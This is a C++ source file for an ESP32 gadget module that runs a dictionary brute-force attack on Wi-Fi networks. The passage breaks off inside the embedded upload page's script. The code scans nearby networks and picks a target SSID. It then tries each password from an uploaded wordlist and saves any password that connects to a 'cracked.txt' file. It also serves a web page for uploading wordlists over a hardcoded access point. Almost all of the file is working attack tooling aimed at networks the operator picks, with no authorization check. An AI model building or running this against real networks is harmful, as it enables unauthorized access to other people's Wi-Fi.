#include "wifi_brute.h"
#include "utils.h"
#include "icons.h"
#include "menu.h"
#include "config.h"
#include "pins.h"
#include <U8g2lib.h>
#include <WiFi.h>
#include <WebServer.h>
#include <SPIFFS.h>
#include <ArduinoJson.h>
#include <esp_wifi.h>

extern U8G2_SSD1306_128X64_NONAME_F_HW_I2C u8g2;
extern WebServer webServer;

// ============= DEDICATED WEB SERVER FOR BRUTE =============
WebServer bruteServer(80);

// ============= CONFIGURATION =============
const char* BRUTE_AP_SSID = "ESP32-Brute";
const char* BRUTE_AP_PASS = "brute1234";
const int ATTEMPT_DELAY = 100;
const int CONNECT_TIMEOUT = 20;
const int PROGRESS_UPDATE = 10;
const int MAX_WORDLISTS = 5;

// ============= STATE =============
bool bruteRunning = false;
String targetSSID = "";
int currentAttempt = 0;
int totalPasswords = 0;
String status = "Idle";
String currentPassword = "";
unsigned long lastAttempt = 0;
unsigned long startTime = 0;
float attemptsPerSecond = 0;
File passwordFile;
String currentWordlist = "";
int wordlistCount = 0;
String wordlistNames[MAX_WORDLISTS];
int wordlistSizes[MAX_WORDLISTS];
int wordlistPasswords[MAX_WORDLISTS];

// Menu variables
int bruteMenuIndex = 0;
int bruteMenuLevel = 0;
String bruteMenuTitle = "WiFi Brute";
int wordlistMenuIndex = 0;
bool inWordlistMenu = false;

// Network storage
struct BruteNetwork {
  String ssid;
  int rssi;
  String encryption;
  int channel;
};
BruteNetwork bruteNetworks[50];
int bruteNetworkCount = 0;

// ============= MENU ITEMS =============
const char* bruteMainItems[] = {
  "Scan Networks",
  "Select Network",
  "Start Attack",
  "Stop Attack",
  "Status",
  "Web Upload",
  "Wordlist Manager",
  "Speed Info",
  "< Back"
};
const int bruteMainCount = 9;

// ============= FORWARD DECLARATIONS =============
void scanBruteNetworks();
void startBruteAttack();
void stopBruteAttack();
void bruteForceLoop();
void drawBruteMainMenu();
void drawBruteNetworkList();
void drawBruteAttackScreen();
void drawBruteStatusScreen();
void drawBruteWebInfo();
void drawBrutePasswordFound();
void drawWordlistManager();
void drawWordlistInfo();
void handleBruteSelect();
void handleBruteButtons();
void drawBruteDisplay();
void showBruteSpeedInfo();
void setupBruteWebRoutes();
void handleBruteUpload();
void scanWordlists();
void selectWordlist(int index);
void deleteWordlist(int index);
void loadWordlist(String filename);

// ============= SETUP =============
void wifiBruteSetup() {
  bruteRunning = false;
  bruteMenuLevel = 0;
  bruteMenuIndex = 0;
  bruteNetworkCount = 0;
  targetSSID = "";
  status = "Idle";
  currentWordlist = "";
  
  // ===== CRITICAL: Initialize SPIFFS =====
  Serial.println("📁 Initializing SPIFFS...");
  if (!SPIFFS.begin(true)) {
    Serial.println("❌ SPIFFS Mount Failed - Formatting...");
    if (SPIFFS.format()) {
      Serial.println("✅ SPIFFS Formatted");
      if (!SPIFFS.begin(true)) {
        Serial.println("❌ SPIFFS Mount Failed After Format!");
        status = "SPIFFS Error!";
      } else {
        Serial.println("✅ SPIFFS Mounted Successfully After Format");
      }
    } else {
      Serial.println("❌ SPIFFS Format Failed!");
      status = "SPIFFS Error!";
    }
  } else {
    Serial.println("✅ SPIFFS Mounted Successfully");
  }
  
  // Setup AP
  WiFi.disconnect(true);
  delay(100);
  WiFi.mode(WIFI_AP_STA);
  delay(100);
  
  bool apStarted = WiFi.softAP(BRUTE_AP_SSID, BRUTE_AP_PASS);
  esp_wifi_set_ps(WIFI_PS_NONE);
  
  // Setup web routes on dedicated server
  setupBruteWebRoutes();
  
  // Start brute server
  bruteServer.begin();
  
  // Scan for wordlists
  scanWordlists();
  
  // Initial scan
  scanBruteNetworks();
  
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawXBMP(56, 5, 16, 16, icon_wifi);
  CenteredStr(25, "WiFi Brute Force");
  
  if (apStarted) {
    String ipText = "IP: " + WiFi.softAPIP().toString();
    CenteredStr(40, ipText.c_str());
    if (wordlistCount > 0) {
      CenteredStr(55, ("✅ " + String(wordlistCount) + " Wordlists").c_str());
    } else {
      CenteredStr(55, "📤 Upload Wordlist");
    }
  } else {
    CenteredStr(40, "AP Failed!");
    CenteredStr(55, "Check Serial");
  }
  u8g2.sendBuffer();
  
  Serial.println("🔓 WiFi Brute Force initialized");
  Serial.printf("📡 AP: %s | Pass: %s\n", BRUTE_AP_SSID, BRUTE_AP_PASS);
  Serial.printf("🌐 IP: %s\n", WiFi.softAPIP().toString().c_str());
  Serial.println("📱 Open browser and go to: http://" + WiFi.softAPIP().toString());
  Serial.printf("📊 Wordlists found: %d\n", wordlistCount);
}

// ============= LOOP =============
void wifiBruteLoop() {
  bruteServer.handleClient();
  
  if (bruteRunning) {
    bruteForceLoop();
  }
  
  handleBruteButtons();
  drawBruteDisplay();
  
  delay(10);
}

// ============= WORDLIST MANAGEMENT - FIXED =============
void scanWordlists() {
  wordlistCount = 0;
  
  // Make sure SPIFFS is mounted
  if (!SPIFFS.begin(true)) {
    Serial.println("❌ Cannot scan - SPIFFS not mounted");
    return;
  }
  
  File root = SPIFFS.open("/");
  if (!root) {
    Serial.println("❌ Failed to open root directory - trying to fix...");
    SPIFFS.end();
    if (!SPIFFS.begin(true)) {
      Serial.println("❌ Still cannot mount SPIFFS");
      return;
    }
    root = SPIFFS.open("/");
    if (!root) {
      Serial.println("❌ Cannot open root directory");
      return;
    }
  }
  
  Serial.println("📂 Scanning root directory...");
  
  File file = root.openNextFile();
  while (file && wordlistCount < MAX_WORDLISTS) {
    String fullName = file.name();
    String fileName = fullName;
    
    // Remove leading slash if present
    if (fileName.startsWith("/")) {
      fileName = fileName.substring(1);
    }
    
    // Skip directories
    if (file.isDirectory()) {
      file = root.openNextFile();
      continue;
    }
    
    Serial.printf("  Found: %s (%d bytes)\n", fileName.c_str(), file.size());
    
    // Only process .txt files that are wordlists (not credentials.json or cracked.txt)
    if (fileName.endsWith(".txt") && fileName != "credentials.json" && fileName != "cracked.txt") {
      wordlistNames[wordlistCount] = fileName;
      wordlistSizes[wordlistCount] = file.size();
      
      // Count passwords - FIXED: Use correct path
      // fullName already has the leading slash, but we need to make sure
      String openPath = fullName;
      if (!openPath.startsWith("/")) {
        openPath = "/" + fullName;
      }
      
      Serial.printf("  📖 Opening: %s\n", openPath.c_str());
      File f = SPIFFS.open(openPath, "r");
      int count = 0;
      int emptyLines = 0;
      int debugCount = 0;
      
      if (f) {
        while (f.available()) {
          String line = f.readStringUntil('\n');
          line.replace("\r", "");
          line.trim();
          
          if (debugCount < 5 && line.length() > 0) {
            Serial.printf("    Line %d: '%s' (len: %d)\n", debugCount+1, line.c_str(), line.length());
            debugCount++;
          }
          
          if (line.length() > 0) {
            count++;
          } else {
            emptyLines++;
          }
        }
        f.close();
        Serial.printf("  📊 Counted %d passwords, %d empty lines\n", count, emptyLines);
      } else {
        Serial.printf("  ❌ Failed to open %s for counting\n", openPath.c_str());
        // Try alternative path
        String altPath = "/" + fileName;
        Serial.printf("  🔄 Trying alternative path: %s\n", altPath.c_str());
        f = SPIFFS.open(altPath, "r");
        if (f) {
          while (f.available()) {
            String line = f.readStringUntil('\n');
            line.replace("\r", "");
            line.trim();
            if (line.length() > 0) count++;
          }
          f.close();
          Serial.printf("  📊 Alternative count: %d\n", count);
        } else {
          Serial.printf("  ❌ Alternative path also failed\n");
        }
      }
      
      wordlistPasswords[wordlistCount] = count;
      wordlistCount++;
      Serial.printf("  📄 Added: %s (%d passwords)\n", fileName.c_str(), count);
    }
    file = root.openNextFile();
  }
  root.close();
  
  Serial.printf("📊 Total wordlists found: %d\n", wordlistCount);
}

void selectWordlist(int index) {
  if (index < 0 || index >= wordlistCount) return;
  currentWordlist = wordlistNames[index];
  status = "Selected: " + currentWordlist;
  Serial.println("📄 Selected wordlist: " + currentWordlist);
}

void deleteWordlist(int index) {
  if (index < 0 || index >= wordlistCount) return;
  String path = "/" + wordlistNames[index];
  if (SPIFFS.exists(path)) {
    SPIFFS.remove(path);
    Serial.println("🗑️ Deleted: " + wordlistNames[index]);
    scanWordlists();
    if (currentWordlist == wordlistNames[index]) {
      currentWordlist = "";
    }
    status = "Deleted: " + wordlistNames[index];
  }
}

void loadWordlist(String filename) {
  String path = "/" + filename;
  if (!SPIFFS.exists(path)) {
    status = "File not found!";
    Serial.println("❌ File not found: " + path);
    return;
  }
  
  if (passwordFile) passwordFile.close();
  passwordFile = SPIFFS.open(path, "r");
  if (!passwordFile) {
    status = "Cannot open!";
    return;
  }
  
  currentWordlist = filename;
  totalPasswords = 0;
  
  while (passwordFile.available()) {
    String line = passwordFile.readStringUntil('\n');
    line.replace("\r", "");
    line.trim();
    if (line.length() > 0) {
      totalPasswords++;
    }
  }
  
  passwordFile.seek(0);
  
  status = "Loaded: " + filename + " (" + String(totalPasswords) + " pwds)";
  Serial.println("📄 Loaded wordlist: " + filename + " (" + String(totalPasswords) + " passwords)");
}

// ============= BUTTON HANDLING =============
void handleBruteButtons() {
  static unsigned long lastDebounce = 0;
  if (millis() - lastDebounce < 150) return;
  lastDebounce = millis();
  
  if (isButtonPressed(BTN_UP)) {
    if (bruteMenuLevel == 1 && bruteNetworkCount > 0) {
      bruteMenuIndex = (bruteMenuIndex - 1 + bruteNetworkCount) % bruteNetworkCount;
    } else if (bruteMenuLevel == 6 && wordlistCount > 0) {
      wordlistMenuIndex = (wordlistMenuIndex - 1 + wordlistCount) % wordlistCount;
    } else {
      bruteMenuIndex = (bruteMenuIndex - 1 + bruteMainCount) % bruteMainCount;
    }
  }
  
  if (isButtonPressed(BTN_DOWN)) {
    if (bruteMenuLevel == 1 && bruteNetworkCount > 0) {
      bruteMenuIndex = (bruteMenuIndex + 1) % bruteNetworkCount;
    } else if (bruteMenuLevel == 6 && wordlistCount > 0) {
      wordlistMenuIndex = (wordlistMenuIndex + 1) % wordlistCount;
    } else {
      bruteMenuIndex = (bruteMenuIndex + 1) % bruteMainCount;
    }
  }
  
  if (isButtonPressed(BTN_SELECT)) {
    handleBruteSelect();
  }
  
  if (isButtonPressed(BTN_BACK)) {
    if (bruteMenuLevel == 6) {
      bruteMenuLevel = 0;
      bruteMenuIndex = 0;
    } else if (bruteMenuLevel > 0 && bruteMenuLevel != 2) {
      bruteMenuLevel = 0;
      bruteMenuIndex = 0;
    } else if (bruteMenuLevel == 2 && !bruteRunning) {
      bruteMenuLevel = 0;
      bruteMenuIndex = 0;
    } else if (bruteMenuLevel == 0) {
      if (bruteRunning) stopBruteAttack();
      exitModule();
      return;
    }
  }
  
  if (isButtonPressed(BTN_RIGHT)) {
    if (bruteMenuLevel == 6 && wordlistCount > 0) {
      deleteWordlist(wordlistMenuIndex);
    }
  }
}

void handleBruteSelect() {
  if (bruteMenuLevel == 0) {
    switch(bruteMenuIndex) {
      case 0: scanBruteNetworks(); break;
      case 1:
        if (bruteNetworkCount > 0) {
          bruteMenuLevel = 1;
          bruteMenuIndex = 0;
          bruteMenuTitle = "SELECT NETWORK";
        } else {
          status = "No networks!";
        }
        break;
      case 2: 
        if (currentWordlist != "") {
          startBruteAttack();
        } else {
          status = "No wordlist selected!";
        }
        break;
      case 3: stopBruteAttack(); break;
      case 4:
        bruteMenuLevel = 3;
        bruteMenuTitle = "STATUS";
        break;
      case 5:
        bruteMenuLevel = 4;
        bruteMenuTitle = "WEB UPLOAD";
        break;
      case 6:
        bruteMenuLevel = 6;
        bruteMenuTitle = "WORDLISTS";
        wordlistMenuIndex = 0;
        scanWordlists();
        break;
      case 7: showBruteSpeedInfo(); break;
      case 8:
        if (bruteRunning) stopBruteAttack();
        exitModule();
        return;
    }
  } else if (bruteMenuLevel == 1) {
    if (bruteNetworkCount > 0 && bruteMenuIndex < bruteNetworkCount) {
      targetSSID = bruteNetworks[bruteMenuIndex].ssid;
      status = "Target: " + targetSSID;
      bruteMenuLevel = 0;
      bruteMenuIndex = 2;
      Serial.println("Target selected: " + targetSSID);
    }
  } else if (bruteMenuLevel == 6) {
    if (wordlistCount > 0 && wordlistMenuIndex < wordlistCount) {
      loadWordlist(wordlistNames[wordlistMenuIndex]);
      bruteMenuLevel = 0;
      bruteMenuIndex = 2;
    }
  }
}

// ============= DISPLAY FUNCTIONS =============
void drawBruteDisplay() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  
  u8g2.drawBox(0, 0, 128, 12);
  u8g2.setDrawColor(0);
  u8g2.drawXBMP(2, 1, 10, 10, icon_wifi);
  u8g2.drawStr(15, 9, bruteMenuTitle.c_str());
  u8g2.setDrawColor(1);
  u8g2.drawLine(0, 12, 128, 12);
  
  if (bruteRunning) {
    u8g2.setCursor(100, 9);
    u8g2.print("🔴");
  } else {
    u8g2.setCursor(100, 9);
    u8g2.print("⚪");
  }
  
  if (bruteMenuLevel == 0) {
    drawBruteMainMenu();
  } else if (bruteMenuLevel == 1) {
    drawBruteNetworkList();
  } else if (bruteMenuLevel == 2) {
    drawBruteAttackScreen();
  } else if (bruteMenuLevel == 3) {
    drawBruteStatusScreen();
  } else if (bruteMenuLevel == 4) {
    drawBruteWebInfo();
  } else if (bruteMenuLevel == 5) {
    drawBrutePasswordFound();
  } else if (bruteMenuLevel == 6) {
    drawWordlistManager();
  }
  
  u8g2.sendBuffer();
}

void drawBruteMainMenu() {
  int visibleItems = 5;
  int startIdx = 0;
  if (bruteMenuIndex >= visibleItems) {
    startIdx = bruteMenuIndex - visibleItems + 1;
  }
  if (startIdx > bruteMainCount - visibleItems) {
    startIdx = bruteMainCount - visibleItems;
  }
  if (startIdx < 0) startIdx = 0;
  
  for (int i = 0; i < visibleItems && (startIdx + i) < bruteMainCount; i++) {
    int idx = startIdx + i;
    int y = 16 + i * 9;
    
    if (idx == bruteMenuIndex) {
      u8g2.setDrawColor(0);
      u8g2.drawBox(0, y - 1, 128, 10);
      u8g2.setDrawColor(1);
      u8g2.setCursor(3, y + 1);
      u8g2.print(">");
      u8g2.setCursor(12, y + 1);
    } else {
      u8g2.setCursor(3, y + 1);
      u8g2.print(" ");
      u8g2.setCursor(12, y + 1);
    }
    u8g2.print(bruteMainItems[idx]);
  }
  
  if (startIdx > 0) {
    u8g2.setCursor(120, 15);
    u8g2.print("^");
  }
  if (startIdx + visibleItems < bruteMainCount) {
    u8g2.setCursor(120, 60);
    u8g2.print("v");
  }
  
  u8g2.setCursor(0, 63);
  if (targetSSID != "") {
    u8g2.print("T:");
    if (targetSSID.length() > 8) {
      u8g2.print(targetSSID.substring(0, 8).c_str());
    } else {
      u8g2.print(targetSSID.c_str());
    }
  } else {
    u8g2.print("No target");
  }
  
  if (currentWordlist != "") {
    u8g2.setCursor(65, 63);
    u8g2.print("WL:");
    if (currentWordlist.length() > 6) {
      u8g2.print(currentWordlist.substring(0, 5).c_str());
    } else {
      u8g2.print(currentWordlist.c_str());
    }
  } else {
    u8g2.setCursor(65, 63);
    u8g2.print("No WL");
  }
}

void drawBruteNetworkList() {
  if (bruteNetworkCount == 0) {
    u8g2.setCursor(2, 25);
    u8g2.print("No networks found");
    u8g2.setCursor(2, 35);
    u8g2.print("Press BACK");
    return;
  }
  
  int visibleItems = 4;
  int startIdx = 0;
  if (bruteMenuIndex >= visibleItems) {
    startIdx = bruteMenuIndex - visibleItems + 1;
  }
  if (startIdx > bruteNetworkCount - visibleItems) {
    startIdx = bruteNetworkCount - visibleItems;
  }
  if (startIdx < 0) startIdx = 0;
  
  for (int i = 0; i < visibleItems && (startIdx + i) < bruteNetworkCount; i++) {
    int idx = startIdx + i;
    int y = 16 + i * 11;
    
    if (idx == bruteMenuIndex) {
      u8g2.setDrawColor(0);
      u8g2.drawBox(0, y - 1, 128, 10);
      u8g2.setDrawColor(1);
      u8g2.setCursor(3, y + 1);
      u8g2.print(">");
      u8g2.setCursor(12, y + 1);
    } else {
      u8g2.setCursor(3, y + 1);
      u8g2.print(" ");
      u8g2.setCursor(12, y + 1);
    }
    
    String ssid = bruteNetworks[idx].ssid;
    if (ssid.length() > 14) ssid = ssid.substring(0, 12) + "..";
    u8g2.print(ssid.c_str());
    
    u8g2.setCursor(95, y + 1);
    int rssi = bruteNetworks[idx].rssi;
    if (rssi > -50) u8g2.print("*****");
    else if (rssi > -60) u8g2.print("****");
    else if (rssi > -70) u8g2.print("***");
    else if (rssi > -80) u8g2.print("**");
    else u8g2.print("*");
  }
  
  if (bruteNetworkCount > 4) {
    u8g2.setCursor(110, 58);
    u8g2.print((bruteMenuIndex / 4) + 1);
    u8g2.print("/");
    u8g2.print((bruteNetworkCount + 3) / 4);
  }
}

void drawBruteAttackScreen() {
  u8g2.setCursor(2, 16);
  u8g2.print("Target: ");
  if (targetSSID.length() > 12) {
    u8g2.println(targetSSID.substring(0, 12).c_str());
    u8g2.setCursor(2, 26);
    u8g2.println(targetSSID.substring(12).c_str());
  } else {
    u8g2.println(targetSSID.c_str());
  }
  
  u8g2.setCursor(2, 36);
  u8g2.print("Status: ");
  if (status.length() > 14) {
    u8g2.println(status.substring(0, 14).c_str());
    u8g2.setCursor(2, 46);
    u8g2.println(status.substring(14).c_str());
  } else {
    u8g2.println(status.c_str());
  }
  
  if (bruteRunning) {
    u8g2.setCursor(2, 56);
    u8g2.print("Speed: ");
    u8g2.print((int)attemptsPerSecond);
    u8g2.print("/sec");
    
    int barWidth = map((int)attemptsPerSecond, 0, 15, 0, 60);
    if (barWidth > 60) barWidth = 60;
    u8g2.drawBox(70, 56, barWidth, 5);
  }
}

void drawBruteStatusScreen() {
  int yPos = 16;
  
  u8g2.setCursor(2, yPos);
  u8g2.print("Target: ");
  if (targetSSID == "") u8g2.print("None");
  else {
    if (targetSSID.length() > 12) {
      u8g2.println(targetSSID.substring(0, 12).c_str());
      yPos += 10;
      u8g2.setCursor(2, yPos);
      u8g2.println(targetSSID.substring(12).c_str());
      yPos += 10;
    } else {
      u8g2.println(targetSSID.c_str());
      yPos += 10;
    }
  }
  
  u8g2.setCursor(2, yPos);
  u8g2.print("Status: ");
  if (status.length() > 14) {
    u8g2.println(status.substring(0, 14).c_str());
    yPos += 10;
    u8g2.setCursor(2, yPos);
    u8g2.println(status.substring(14).c_str());
    yPos += 10;
  } else {
    u8g2.println(status.c_str());
    yPos += 10;
  }
  
  u8g2.setCursor(2, yPos);
  u8g2.print("Wordlist: ");
  if (currentWordlist == "") {
    u8g2.print("None");
  } else if (currentWordlist.length() > 12) {
    u8g2.println(currentWordlist.substring(0, 12).c_str());
    yPos += 10;
    u8g2.setCursor(2, yPos);
    u8g2.println(currentWordlist.substring(12).c_str());
    yPos += 10;
  } else {
    u8g2.println(currentWordlist.c_str());
    yPos += 10;
  }
  
  if (bruteRunning) {
    u8g2.setCursor(2, yPos);
    u8g2.print("Attempt: ");
    u8g2.print(currentAttempt);
    u8g2.print("/");
    u8g2.println(totalPasswords);
    yPos += 10;
    
    u8g2.setCursor(2, yPos);
    u8g2.print("Speed: ");
    u8g2.print((int)attemptsPerSecond);
    u8g2.print("/sec");
    yPos += 10;
    
    if (totalPasswords > 0) {
      int percent = (currentAttempt * 100) / totalPasswords;
      u8g2.setCursor(2, yPos);
      u8g2.print("Progress: ");
      u8g2.print(percent);
      u8g2.print("%");
      u8g2.drawBox(70, yPos, map(percent, 0, 100, 0, 50), 5);
    }
  }
  
  u8g2.setCursor(2, 58);
  u8g2.print("SPIFFS: ");
  size_t total = SPIFFS.totalBytes();
  size_t used = SPIFFS.usedBytes();
  u8g2.print(used / 1024);
  u8g2.print("/");
  u8g2.print(total / 1024);
  u8g2.print("KB");
}

void drawBruteWebInfo() {
  u8g2.setCursor(2, 16);
  u8g2.print("UPLOAD WORDLIST");
  u8g2.setCursor(2, 26);
  u8g2.print("1. Connect to AP:");
  u8g2.setCursor(2, 34);
  u8g2.print(BRUTE_AP_SSID);
  u8g2.setCursor(2, 44);
  u8g2.print("2. Open browser:");
  u8g2.setCursor(2, 52);
  u8g2.print(WiFi.softAPIP().toString().c_str());
  u8g2.setCursor(2, 60);
  u8g2.print("3. Upload .txt file");
}

void drawBrutePasswordFound() {
  u8g2.setCursor(2, 16);
  u8g2.print("✅ PASSWORD FOUND!");
  u8g2.setCursor(2, 28);
  u8g2.print("SSID: ");
  u8g2.print(targetSSID.c_str());
  u8g2.setCursor(2, 40);
  u8g2.print("Pass: ");
  u8g2.print(currentPassword.c_str());
  u8g2.setCursor(2, 52);
  u8g2.print("Attempts: ");
  u8g2.print(currentAttempt);
}

void drawWordlistManager() {
  u8g2.setCursor(2, 16);
  u8g2.print("📄 WORDLISTS");
  u8g2.drawLine(0, 20, 128, 20);
  
  if (wordlistCount == 0) {
    u8g2.setCursor(2, 32);
    u8g2.print("No wordlists found");
    u8g2.setCursor(2, 44);
    u8g2.print("Upload via Web");
    u8g2.setCursor(2, 56);
    u8g2.print("http://");
    u8g2.print(WiFi.softAPIP().toString().c_str());
    return;
  }
  
  int visibleItems = 3;
  int startIdx = 0;
  if (wordlistMenuIndex >= visibleItems) {
    startIdx = wordlistMenuIndex - visibleItems + 1;
  }
  if (startIdx > wordlistCount - visibleItems) {
    startIdx = wordlistCount - visibleItems;
  }
  if (startIdx < 0) startIdx = 0;
  
  for (int i = 0; i < visibleItems && (startIdx + i) < wordlistCount; i++) {
    int idx = startIdx + i;
    int y = 26 + i * 12;
    
    if (idx == wordlistMenuIndex) {
      u8g2.setDrawColor(0);
      u8g2.drawBox(0, y - 1, 128, 12);
      u8g2.setDrawColor(1);
      u8g2.setCursor(3, y + 1);
      u8g2.print(">");
      u8g2.setCursor(12, y + 1);
    } else {
      u8g2.setCursor(3, y + 1);
      u8g2.print(" ");
      u8g2.setCursor(12, y + 1);
    }
    
    String name = wordlistNames[idx];
    if (name.length() > 10) name = name.substring(0, 8) + "..";
    u8g2.print(name.c_str());
    
    u8g2.setCursor(80, y + 1);
    u8g2.print(wordlistPasswords[idx]);
    u8g2.print("pw");
    
    if (currentWordlist == wordlistNames[idx]) {
      u8g2.setCursor(115, y + 1);
      u8g2.print("✓");
    }
  }
  
  u8g2.setCursor(2, 63);
  u8g2.print("SEL:Load RGT:Del");
  
  if (wordlistMenuIndex >= visibleItems) {
    u8g2.setCursor(120, 24);
    u8g2.print("^");
  }
  if (wordlistMenuIndex + visibleItems < wordlistCount) {
    u8g2.setCursor(120, 62);
    u8g2.print("v");
  }
}

void showBruteSpeedInfo() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  u8g2.drawXBMP(56, 2, 16, 16, icon_wifi);
  CenteredStr(18, "SPEED OPTIMIZATIONS");
  CenteredStr(30, "⚡ Delay: 100ms");
  CenteredStr(38, "⚡ Timeout: 20");
  CenteredStr(46, "⚡ Power: Max TX");
  CenteredStr(54, "⚡ Tests ALL passwords");
  CenteredStr(63, "~10 attempts/second");
  u8g2.sendBuffer();
  delay(3000);
  bruteMenuLevel = 0;
  bruteMenuIndex = 0;
}

// ============= NETWORK SCANNER =============
void scanBruteNetworks() {
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_6x10_tr);
  CenteredStr(30, "Scanning...");
  u8g2.sendBuffer();
  
  bruteNetworkCount = 0;
  int n = WiFi.scanNetworks();
  
  for (int i = 0; i < n && i < 50; i++) {
    String ssid = WiFi.SSID(i);
    if (ssid.length() > 0 && ssid.length() < 50) {
      bruteNetworks[bruteNetworkCount].ssid = ssid;
      bruteNetworks[bruteNetworkCount].rssi = WiFi.RSSI(i);
      bruteNetworks[bruteNetworkCount].channel = WiFi.channel(i);
      bruteNetworkCount++;
    }
  }
  
  WiFi.scanDelete();
  status = "Found " + String(bruteNetworkCount) + " nets";
  bruteMenuIndex = 0;
  
  if (bruteNetworkCount > 0) {
    bruteMenuLevel = 1;
  } else {
    bruteMenuLevel = 0;
  }
  
  Serial.println("Scan complete: " + String(bruteNetworkCount) + " networks found");
}

// ============= ATTACK FUNCTIONS =============
void startBruteAttack() {
  if (targetSSID == "") {
    status = "No target!";
    return;
  }
  
  if (currentWordlist == "") {
    status = "No wordlist selected!";
    return;
  }
  
  String path = "/" + currentWordlist;
  if (!SPIFFS.exists(path)) {
    status = "Wordlist not found!";
    Serial.println("❌ Wordlist not found: " + path);
    return;
  }
  
  File file = SPIFFS.open(path, "r");
  if (!file) {
    status = "Cannot read!";
    return;
  }
  
  totalPasswords = 0;
  while (file.available()) {
    String line = file.readStringUntil('\n');
    line.replace("\r", "");
    line.trim();
    if (line.length() > 0) {
      totalPasswords++;
    }
  }
  file.close();
  
  if (totalPasswords == 0) {
    status = "Wordlist empty!";
    return;
  }
  
  currentAttempt = 0;
  bruteRunning = true;
  status = "Attacking...";
  currentPassword = "";
  lastAttempt = 0;
  startTime = millis();
  attemptsPerSecond = 0;
  
  if (passwordFile) passwordFile.close();
  passwordFile = SPIFFS.open(path, "r");
  
  bruteMenuLevel = 2;
  bruteMenuTitle = "ATTACKING";
  
  Serial.println("🔥 Attack started on: " + targetSSID);
  Serial.println("📊 Total passwords: " + String(totalPasswords));
  Serial.println("📄 Wordlist: " + currentWordlist);
}

void stopBruteAttack() {
  if (bruteRunning) {
    bruteRunning = false;
    if (passwordFile) passwordFile.close();
    WiFi.disconnect(true);
    status = "Stopped";
    Serial.println("⛔ Attack stopped");
  } else {
    status = "No attack";
  }
}

void bruteForceLoop() {
  if (!bruteRunning) return;
  
  if (millis() - lastAttempt < ATTEMPT_DELAY) return;
  lastAttempt = millis();
  
  if (!passwordFile || !passwordFile.available()) {
    if (passwordFile) passwordFile.close();
    bruteRunning = false;
    status = "Password not found";
    bruteMenuTitle = "FAILED";
    Serial.println("❌ Attack completed - Password not found");
    return;
  }
  
  currentPassword = passwordFile.readStringUntil('\n');
  currentPassword.replace("\r", "");
  currentPassword.trim();
  
  if (currentPassword.length() == 0) return;
  
  currentAttempt++;
  status = "Testing: " + currentPassword;
  
  unsigned long elapsed = millis() - startTime;
  if (elapsed > 0) {
    attemptsPerSecond = (float)currentAttempt * 1000.0 / elapsed;
  }
  
  if (currentAttempt % 20 == 0) {
    Serial.println("[" + String(currentAttempt) + "/" + String(totalPasswords) + "] Testing: " + currentPassword);
  }
  
  WiFi.begin(targetSSID.c_str(), currentPassword.c_str());
  
  int timeout = CONNECT_TIMEOUT;
  bool connected = false;
  
  for (int i = 0; i < timeout; i++) {
    delay(100);
    if (WiFi.status() == WL_CONNECTED) {
      connected = true;
      break;
    }
    bruteServer.handleClient();
  }
  
  if (connected) {
    if (passwordFile) passwordFile.close();
    bruteRunning = false;
    
    status = "SUCCESS! Password: " + currentPassword;
    bruteMenuTitle = "PASSWORD FOUND!";
    bruteMenuLevel = 5;
    
    Serial.println("========================================");
    Serial.println("✅ PASSWORD FOUND!");
    Serial.println("SSID: " + targetSSID);
    Serial.println("Password: " + currentPassword);
    Serial.println("Attempts: " + String(currentAttempt) + "/" + String(totalPasswords));
    Serial.println("========================================");
    
    File result = SPIFFS.open("/cracked.txt", "w");
    if (result) {
      result.println("=== CRACKED NETWORK ===");
      result.print("SSID: "); result.println(targetSSID);
      result.print("Password: "); result.println(currentPassword);
      result.print("Attempts: "); result.println(currentAttempt);
      result.close();
    }
    
    WiFi.disconnect(true);
    delay(5000);
    bruteMenuLevel = 0;
    bruteMenuIndex = 0;
    
  } else {
    WiFi.disconnect(true);
    delay(10);
  }
}

// ============= WEB INTERFACE =============
void setupBruteWebRoutes() {
  bruteServer.on("/", HTTP_GET, []() {
    String html = R"rawliteral(
<!DOCTYPE html>
<html>
<head>
  <meta charset="UTF-8">
  <meta name="viewport" content="width=device-width, initial-scale=1.0">
  <title>ESP32 - Upload Wordlist</title>
  <style>
    body{background:#0a0a0a;color:#00ff41;font-family:'Courier New',monospace;padding:20px;display:flex;justify-content:center;align-items:center;min-height:100vh;margin:0}
    .container{max-width:500px;width:100%;background:#111;border:2px solid #00ff41;border-radius:10px;padding:30px;text-align:center}
    h1{font-size:24px;margin-bottom:10px;color:#00ff41}
    .subtitle{font-size:14px;color:#00aa33;margin-bottom:30px}
    .speed-badge{background:#003311;padding:5px;border-radius:5px;font-size:12px;margin-bottom:20px;color:#ffaa00}
    input[type="file"]{width:100%;padding:15px;margin:10px 0;background:#000;border:1px solid #00ff41;color:#00ff41;font-family:'Courier New',monospace;cursor:pointer}
    button{width:100%;padding:15px;margin:10px 0;background:#000;border:1px solid #00ff41;color:#00ff41;font-family:'Courier New',monospace;font-size:18px;font-weight:bold;cursor:pointer;transition:all 0.3s}
    button:hover{background:#00ff41;color:#000}
    #status{margin-top:20px;padding:10px;border-left:3px solid #00ff41;min-height:20px;word-break:break-all}
    .info{margin-top:20px;font-size:12px;color:#006622;border-top:1px solid #003311;padding-top:15px}
    .success{color:#00ff41}
    .error{color:#ff4444}
    .file-info{color:#00aa33;font-size:12px;margin-top:5px}
  </style>
</head>
<body>
  <div class="container">
    <h1>📤 UPLOAD WORDLIST</h1>
    <div class="subtitle">WiFi Brute Force</div>
    <div class="speed-badge">⚡ ~10 attempts/second</div>
    <form id="uploadForm" enctype="multipart/form-data">
      <input type="file" name="file" accept=".txt" required>
      <div class="file-info" id="fileName">No file selected</div>
      <button type="submit">📤 UPLOAD</button>
    </form>
    <div id="status">Ready for upload...</div>
    <div class="info">
      <div>📁 Supported: .txt files (one password per line)</div>
      <div>🔗 AP: ESP32-Brute | Pass: brute1234</div>
      <div>⚡ Tests ALL passwords - No skipping!</div>
    </div>
  </div>
  <script>
    const fileInput = document.querySelector('input[type="file"]');
    fileInput.addEventListener('change', function() {
      if (this.files && this.files.length > 0) {
        document.getElementById('fileName').textContent = '📄 ' + this.files[0].name + ' (' + (this.files[0].size/1024).toFixed(1) + ' KB)';
      }
    });
    
    document.getElementById('uploadForm').onsubmit = async (e) => {
      e.preventDefault();
      const formData = new FormData(e.target);
      const statusDiv = document.getElementById('status');
      
      if (!fileInput.files || fileInput.files.length === 0) {
